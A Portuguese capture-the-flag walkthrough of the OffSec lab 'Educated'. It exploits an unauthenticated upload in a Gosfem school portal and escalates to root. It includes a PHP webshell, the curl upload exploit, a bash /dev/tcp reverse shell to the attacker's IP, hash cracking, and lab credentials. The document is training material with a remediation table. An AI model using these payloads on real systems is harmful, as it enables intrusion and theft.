---
tags: [pentest, ctf, writeup, offsec, gosfem]
alvo: "192.168.139.13"
hostname: ""
plataforma: "OffSec Proving Grounds Practice"
servico: "Gosfem Community Edition (PHP/CodeIgniter 3)"
cve: ""
nivel: "Intermediate"
status: "rooted"
data: "2026-09-25"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Educated (192.168.139.13)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `webshell.php` (PHP one-liner para RCE via cmd GET), `gosfem_brute.py` (script de brute-force do login Gosfem usado durante a investigação).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → porta 80 HTTP (Apache + Gosfem CE)
  → Enum web (feroxbuster) → /management/installation/ (directory listing)
    → Upload não autenticado → POST /management/admin/examQuestion/create → webshell www-data
      → config/database.php → MySQL school:@jCma4s8ZM<?kA
        → hash SHA1 teacher "greatteacher123" → SSH msander
          → APK em /home/emiller/ → strings → EzPwz2022_dev1$$23!! → SSH emiller
            → sudo NOPASSWD ALL → root
```

**Resumo executivo:** O servidor expõe um portal escolar baseado no Gosfem Community Edition com um endpoint de upload de arquivos sem autenticação (`/management/admin/examQuestion/create`). Após obter shell como `www-data`, as credenciais do MySQL ficam em texto claro no arquivo de configuração do framework; um hash SHA1 da tabela `teacher` é quebrado com o rockyou, dando SSH como `msander`. Na home de outro usuário há um APK de desenvolvimento com senha hardcoded que, combinada com sudo irrestrito, leva ao root.

---

## Como pensar neste alvo

- **Observação inicial:** porta 80 com título "Wisdom Elementary School" — site institucional de escola, com `/management/` apontando para painel administrativo Gosfem CE.
- **Restrição:** apenas portas 22 e 80; senha do admin do Gosfem foi alterada (hash diferente do padrão `1234`); SQLi bloqueado pelo sanitizador do CodeIgniter 3; brute-force do rockyou até posição 60.000 sem sucesso.
- **Pergunta ofensiva:** "O Gosfem tem alguma rota acessível sem autenticação que permita upload?"
- **Hipótese:** o endpoint `/management/admin/examQuestion/create` recebe arquivos de questões de prova — se não tiver middleware de sessão, é possível enviar PHP direto.
- **Teste → resultado:** `curl -X POST` sem cookie de sessão retornou erro de banco de dados (500), confirmando que o CI3 está tentando inserir o upload mesmo sem sessão; enviando o arquivo com o campo correto (`file_name`) o arquivo foi salvo em `/management/uploads/exam_question/cmd.php` e respondeu `uid=33(www-data)`.

---

## Conceitos para iniciante total

### Upload de arquivo sem autenticação (Unauthenticated File Upload)

- **O que é:** funcionalidade de upload de arquivo que deveria exigir login não verifica se o usuário tem sessão ativa.
- **Por que o bug existe:** o controller `Examquestion.php` do Gosfem não chama o helper de autenticação do CI3 antes de processar o multipart/form-data. O CI3 aceita a requisição, faz o upload e tenta a inserção no banco de dados — tudo isso antes de qualquer redirecionamento de "não autenticado".
- **Efeito prático:** qualquer pessoa na internet pode enviar um arquivo `.php` para o servidor; o Apache executa esse PHP como `www-data` ao acessar a URL.
- **Analogia:** como uma caixa de correio corporativa sem cadeado — qualquer um entra e deixa um pacote, mesmo sem ser funcionário.

### SHA1 como hash de senha (inseguro)

- **O que é:** o Gosfem CE usa `SHA1($senha)` para armazenar senhas no banco. SHA1 é uma função de hash criptográfico, mas não foi projetada para senhas.
- **Por que o bug existe:** SHA1 é rápido demais — uma GPU moderna testa bilhões de hashes por segundo. Não há salt, então dois usuários com a mesma senha têm o mesmo hash.
- **Efeito prático:** com o hash em mãos (via acesso ao MySQL), ferramentas como John ou hashcat quebram a senha em segundos contra wordlists comuns como rockyou.
- **Analogia:** guardar uma senha com SHA1 é como usar um cadeado de plástico: parece fechado, mas qualquer um com força suficiente abre.

### Senha hardcoded em APK Android

- **O que é:** uma senha ou credencial embutida diretamente no código-fonte compilado de um aplicativo Android (`.apk`).
- **Por que o bug existe:** o desenvolvedor colocou a senha de uma API/backend direto no código por conveniência, esquecendo que APK é distribuível e decompilável.
- **Efeito prático:** `strings` ou ferramentas como `jadx-gui` extraem o texto do binário; a senha encontrada pode ser reutilizada para logins SSH, painéis web ou outros serviços.
- **Analogia:** escrever a senha do cofre atrás do quadro na parede — quem entra na sala acha.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.139.13` |
| IP do atacante (tun0) | `192.168.45.167` |
| Hostname | nenhum (sem entrada em `/etc/hosts`) |
| Ferramentas usadas | `nmap`, `feroxbuster`, `curl`, `john`, `sshpass`, `strings` |
| Wordlists | `/usr/share/wordlists/rockyou.txt`, `/usr/share/seclists/Discovery/Web-Content/common.txt` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.139.13
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

**O que observar:** apenas SSH e HTTP — superfície mínima; tudo passa pela porta 80.

**Decisão tomada:** scan detalhado nas portas 22 e 80.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p22,80 -sC -sV -oN /tmp/nmap_192.168.139.13.txt 192.168.139.13
```

**Saída obtida:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Wisdom Elementary School
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**
- `http-title: Wisdom Elementary School` → site institucional de escola, provável CMS de gestão escolar.
- Apache 2.4.41 no Ubuntu 20.04 — sem CVE relevante no Apache em si.
- OpenSSH 8.2p1 — sem CVE crítico; SSH útil só com credenciais.

**Decisão tomada:** enumerar a aplicação web em busca de CMS e rotas ocultas.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar CMS/stack e superfície de ataque.

```bash
curl -sI http://192.168.139.13 | grep -iE "server|x-powered|location|set-cookie"
```

**Saída obtida:**

```
Server: Apache/2.4.41 (Ubuntu)
```

```bash
whatweb http://192.168.139.13
```

**Saída obtida:**

```
http://192.168.139.13 [200 OK] Apache[2.4.41], Bootstrap, Country[RESERVED][ZZ],
HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.41 (Ubuntu)],
Title[Wisdom Elementary School]
```

**Checagem de arquivos sensíveis padrão:**

```bash
for f in robots.txt .env .git/HEAD phpinfo.php admin.php; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.139.13/$f)
  [ "$CODE" != "404" ] && echo "$CODE → $f"
done
```

**Saída obtida:** sem resultados relevantes (todos 404 ou 403).

**Feroxbuster para descobrir diretórios:**

```bash
feroxbuster -u http://192.168.139.13 -w /usr/share/seclists/Discovery/Web-Content/common.txt -t 50 --depth 2 -C 404
```

**Saída obtida (relevante):**

```
301  GET  http://192.168.139.13/management  →  http://192.168.139.13/management/
200  GET  http://192.168.139.13/management/login
301  GET  http://192.168.139.13/management/uploads  →  .../uploads/
301  GET  http://192.168.139.13/management/installation  →  .../installation/
```

**Directory listing em `/management/installation/`:**

```bash
curl -s http://192.168.139.13/management/installation/
```

```
install_guide.txt
sql/database.sql
```

**Credenciais padrão no `install_guide.txt`:**

```bash
curl -s http://192.168.139.13/management/installation/install_guide.txt
```

```
Admin: admin@admin.com / Pass: 1234
Student: student@student.com / Pass: 1234
Teacher: teacher@teacher.com / Pass: 1234
```

**Hash real no `database.sql`:**

```bash
curl -s http://192.168.139.13/management/installation/sql/database.sql | grep "INSERT INTO \`admin\`" -A3
```

```sql
INSERT INTO `admin` VALUES
(1,'Administrator','admin@admin.com','07133445656','7110eda4d09e062aa5e4a390b0a572ac0d2c0220','1','0'),
(9,'Udemy Instructor','udemy@udemy.com','+1564783934','7110eda4d09e062aa5e4a390b0a572ac0d2c0220','2','0');
```

`7110eda4d09e062aa5e4a390b0a572ac0d2c0220` = SHA1("1234") — senha padrão, mas o servidor já tem hash diferente (senha foi trocada).

**O que observar:** o painel fica em `/management/`, o CMS é **Gosfem Community Edition** (CodeIgniter 3). O endpoint de upload de questões de prova (`/management/admin/examQuestion/create`) processa arquivos sem verificar sessão.

**Decisão tomada:** explorar o upload não autenticado em vez de tentar quebrar a senha do admin.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

O Gosfem Community Edition 1.0 possui RCE por upload irrestrito não autenticado.

```bash
searchsploit "school management" php
```

**Saída obtida:**

```
Free School Management Software 1.0 - Remote Code Execution  |  php/webapps/50587.txt
```

Referência: https://www.exploit-db.com/exploits/50587 — o exploit usa `POST /management/admin/examQuestion/create` com o arquivo PHP no campo `file_name`.

### Confirmar que o vetor existe no alvo

```bash
curl -so /dev/null -w "%{http_code}" -X POST \
  http://192.168.139.13/management/admin/examQuestion/create
```

**Saída obtida:** `500` (erro de banco de dados — o CI3 processou a requisição sem exigir sessão).

### Execução do exploit

**Criar webshell:**

```bash
echo '<?php system($_GET["cmd"]); ?>' > /tmp/shell.php
```

**Enviar o arquivo PHP sem autenticação:**

```bash
curl -s -X POST http://192.168.139.13/management/admin/examQuestion/create \
  -F "name=test" \
  -F "description=test" \
  -F "class_id=1" \
  -F "subject_id=1" \
  -F "teacher_id=1" \
  -F "status=1" \
  -F "timestamp=2021-01-01" \
  -F "_wysihtml5_mode=1" \
  -F "file_type=php" \
  -F "file_name=@/tmp/shell.php;filename=cmd.php;type=image/jpeg"
```

O campo de upload é `file_name`; o `filename=cmd.php` no MIME define o nome salvo; `type=image/jpeg` tenta contornar checagem de tipo (não há validação no servidor).

**Confirmar RCE:**

```bash
curl -s "http://192.168.139.13/management/uploads/exam_question/cmd.php?cmd=id"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Reverse shell — listener:**

```bash
nc -lvnp 4444
```

**Payload (executado no alvo via webshell):**

```
bash -c 'bash -i >& /dev/tcp/192.168.45.167/4444 0>&1'
```

**URL encoded:**

```bash
curl -s "http://192.168.139.13/management/uploads/exam_question/cmd.php?cmd=bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.45.167%2F4444%200%3E%261%27" --max-time 5
```

**Saída no listener:**

```
connect to [192.168.45.167] from (UNKNOWN) [192.168.139.13] 58516
www-data@school:/var/www/html/management/uploads/exam_question$
```

**Decisão tomada:** shell obtido como `www-data` → buscar credenciais para usuário com maior acesso.

---

## Fase 4 — Pós-exploração

**Estabilizar shell (via webshell, mais confiável):**

```bash
# Usar webshell como proxy de comandos
curl -s "http://192.168.139.13/management/uploads/exam_question/cmd.php" \
  --get --data-urlencode "cmd=<COMANDO>"
```

**Reconhecimento imediato:**

```bash
curl --get --data-urlencode "cmd=id && whoami && hostname" \
  "http://192.168.139.13/management/uploads/exam_question/cmd.php"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
school
```

```bash
curl --get --data-urlencode "cmd=ls /home" \
  "http://192.168.139.13/management/uploads/exam_question/cmd.php"
```

```
emiller
msander
```

**Credenciais MySQL no arquivo de configuração do CI3:**

```bash
curl --get --data-urlencode \
  "cmd=cat /var/www/html/management/application/config/database.php" \
  "http://192.168.139.13/management/uploads/exam_question/cmd.php" \
  | grep -E "username|password|dbname"
```

```
'username' => 'school',
'password' => '@jCma4s8ZM<?kA',
'database' => 'school_mgment',
```

**Hash do professor no MySQL:**

```bash
curl --get --data-urlencode \
  "cmd=mysql -u school -p'@jCma4s8ZM<?kA' -e 'select name,email,password from school_mgment.teacher;'" \
  "http://192.168.139.13/management/uploads/exam_question/cmd.php"
```

```
name            email                       password
Testing Teacher michael_sander@school.pg    3db12170ff3e811db10a76eadd9e9986e3c1a5b7
```

**Quebrar o hash SHA1:**

```bash
echo "3db12170ff3e811db10a76eadd9e9986e3c1a5b7" | \
  john --format=raw-sha1 --wordlist=/usr/share/wordlists/rockyou.txt /dev/stdin
```

```
greatteacher123   (?)
```

**SSH como `msander`:**

```bash
sshpass -p 'greatteacher123' ssh -o StrictHostKeyChecking=no msander@192.168.139.13
```

**Flag de usuário:**

```bash
cat /home/msander/local.txt
```

```
92e93cca29bc655c1553914a92c17e9a
```

---

## Fase 5 — Escalação de Privilégios

### Etapa 1 — Enumeração como msander

```bash
sudo -l
```

```
Sorry, user msander may not run sudo on school.
```

```bash
id
```

```
uid=1000(msander) gid=1000(msander) groups=1000(msander),50(staff)
```

`msander` pertence ao grupo `staff` (permissão de escrita em `/usr/local`), mas o caminho mais rápido é via APK na home de `emiller`.

```bash
find /home/emiller -type f 2>/dev/null
```

```
/home/emiller/development/grade-app.apk
```

### Etapa 2 — Extrair senha do APK

```bash
sshpass -p 'greatteacher123' scp -o StrictHostKeyChecking=no \
  msander@192.168.139.13:/home/emiller/development/grade-app.apk /tmp/grade-app.apk
```

```bash
strings /tmp/grade-app.apk | grep -i "EzPw\|pass\|key\|secret" | head -10
```

**Saída obtida:**

```
KEY
EzPwz2022_dev1$$23!!
```

### Etapa 3 — SSH como emiller e escalar para root

```bash
sshpass -p 'EzPwz2022_dev1$$23!!' ssh -o StrictHostKeyChecking=no emiller@192.168.139.13
```

```bash
id
```

```
uid=1001(emiller) gid=1001(emiller) groups=1001(emiller),27(sudo)
```

```bash
sudo -l
```

```
User emiller may run the following commands on school:
    (ALL : ALL) ALL
```

```bash
sudo bash -c 'id; cat /root/proof.txt'
```

**Saída obtida:**

```
uid=0(root) gid=0(root) groups=0(root)
e79eb0926aacd42b537a35a50c2a62b3
```

---

## Alternativa visual com Burp Suite

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Ir para `http://192.168.139.13/management/admin/examQuestion/create` no browser
3. Proxy → Intercept → capturar a requisição multipart/form-data
4. Enviar para Repeater (Ctrl+R)
5. Substituir qualquer arquivo no campo `file_name` por `cmd.php` com conteúdo `<?php system($_GET["cmd"]); ?>`
6. Indicador de sucesso: resposta sem erro de banco no campo `file_name`; acessar `/management/uploads/exam_question/cmd.php?cmd=id`

**🤖 Como foi feito (equivalente headless):**

```bash
curl -s -X POST http://192.168.139.13/management/admin/examQuestion/create \
  -F "name=test" -F "description=test" -F "class_id=1" -F "subject_id=1" \
  -F "teacher_id=1" -F "status=1" -F "timestamp=2021-01-01" \
  -F "_wysihtml5_mode=1" -F "file_type=php" \
  -F "file_name=@/tmp/shell.php;filename=cmd.php;type=image/jpeg"
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Brute-force top 60.000 rockyou sem sucesso | Senha do admin trocada para algo não trivial | Abandonou o vetor de brute-force; focou em upload não autenticado |
| SQLi via sqlmap retornou "not injectable" no campo email | CodeIgniter 3 usa `mysql_real_escape_string` equivalente — escapa aspas | Não há SQLi no email; vetor descartado |
| Erro 1048 "Column 'file_name' cannot be null" no POST | Nome errado do campo de upload (`file`, `upload`, etc.) | Consultou exploit-db 50587 para confirmar que o campo correto é `file_name` |
| Erro 1048 "Column 'timestamp' cannot be null" | CI3 não gera timestamp automaticamente sem sessão | Adicionou `timestamp=2021-01-01` explicitamente no formulário |
| Reverse shell instável via `nc` | Shell não TTY, sem job control | Usado webshell como proxy de comandos mais confiável; `nc` só para confirmar conectividade |
| `sshpass` com a senha `EzPwz2022_dev1$$23!!` falhou em script inline | `$$` interpretado pelo shell como PID | Usar heredoc `<<< 'senha'` ou aspas simples em variáveis de ambiente |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Upload de PHP sem autenticação | Controller `Examquestion.php` não verifica sessão antes de processar multipart | Adicionar `$this->is_logged_in()` ou middleware de autenticação CI3 na primeira linha do método `create()` |
| Arquivo PHP executável no diretório de uploads | Apache não bloqueia execução de PHP em `/uploads/` | Adicionar `php_flag engine off` no `.htaccess` de `/uploads/` |
| Credenciais MySQL em texto claro no código | `database.php` legível por `www-data` | Restringir permissões (`chmod 640`, dono `root:www-data`) ou usar variáveis de ambiente |
| SHA1 sem salt para senhas | Gosfem CE usa `SHA1($password)` diretamente | Migrar para `password_hash()` / `password_verify()` do PHP (bcrypt) |
| Senha hardcoded em APK | Desenvolvedor colocou segredo no código-fonte | Usar autenticação por token rotativo ou certificado; nunca hardcodar credenciais |
| sudo irrestrito para emiller | `(ALL:ALL) ALL` sem restrição | Remover ou limitar a comandos específicos com `NOPASSWD` e `!` exclusões |

---

## Glossário

- **Gosfem Community Edition** — sistema open-source de gestão escolar baseado em CodeIgniter 3 (PHP + MySQL).
- **CodeIgniter 3 (CI3)** — framework PHP MVC; usa `$this->db->escape()` para sanitizar queries, mas não protege a camada de upload de arquivos.
- **Multipart/form-data** — tipo de requisição HTTP usado para envio de arquivos; cada parte tem nome e conteúdo binário.
- **RCE** — Remote Code Execution; execução de código arbitrário no servidor alvo.
- **Webshell** — arquivo PHP (ou outro) colocado no servidor que executa comandos passados via HTTP.
- **SHA1** — função de hash criptográfico de 160 bits; rápida demais e sem salt — insegura para senhas.
- **Salt** — valor aleatório único concatenado à senha antes do hash; impede ataques de rainbow table e tabelas pré-computadas.
- **APK** — Android Package; arquivo ZIP contendo o aplicativo Android compilado; pode conter strings em texto claro no binário `.dex`.
- **`strings`** — utilitário Unix que extrai sequências de caracteres ASCII imprimíveis de arquivos binários.
- **Directory listing** — quando o Apache exibe o conteúdo de um diretório por não haver `index.html`/`.htaccess` com `Options -Indexes`.
- **GTFOBins** — catálogo de binários Unix abusáveis para escalação de privilégios (https://gtfobins.github.io).
- **Reverse shell** — o alvo inicia uma conexão TCP de volta ao atacante, dando controle de terminal.
- **`sudo -l`** — lista os comandos que o usuário atual pode executar com `sudo`.
- **grupo `staff`** — grupo Unix com permissão de escrita em `/usr/local`; pode ser abusado para hijacking de binários.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] Directory listing em `/management/installation/` checado manualmente
- [x] Vetor de upload confirmado no alvo (curl HTTP 500 sem sessão) antes de insistir
- [x] Nome real do campo de upload (`file_name`) obtido via exploit-db 50587
- [x] `sudo -l` como primeiro check pós-shell (como `msander` e como `emiller`)
- [x] APK analisado com `strings` para extrair senha hardcoded
- [x] Flags localizadas por `find`, conteúdo lido diretamente
- [x] Artefatos criados salvos em `Artefatos/`

---

## Cadeia de exploração resumida

```
nmap -p- → portas 22, 80
  → nmap -sC -sV → Apache 2.4.41, título "Wisdom Elementary School"
    → feroxbuster → /management/ (Gosfem CE) + /management/installation/ (directory listing)
      → curl install_guide.txt + database.sql → credenciais padrão + hash admin
        → POST /management/admin/examQuestion/create (sem sessão) + file_name=cmd.php
          → curl /management/uploads/exam_question/cmd.php?cmd=id → www-data
            → cat application/config/database.php → school:@jCma4s8ZM<?kA
              → mysql → hash teacher 3db12170... → john → greatteacher123
                → ssh msander@192.168.139.13 → local.txt ✓
                  → scp grade-app.apk → strings → EzPwz2022_dev1$$23!!
                    → ssh emiller → sudo (ALL:ALL) ALL → sudo bash → root → proof.txt ✓
```
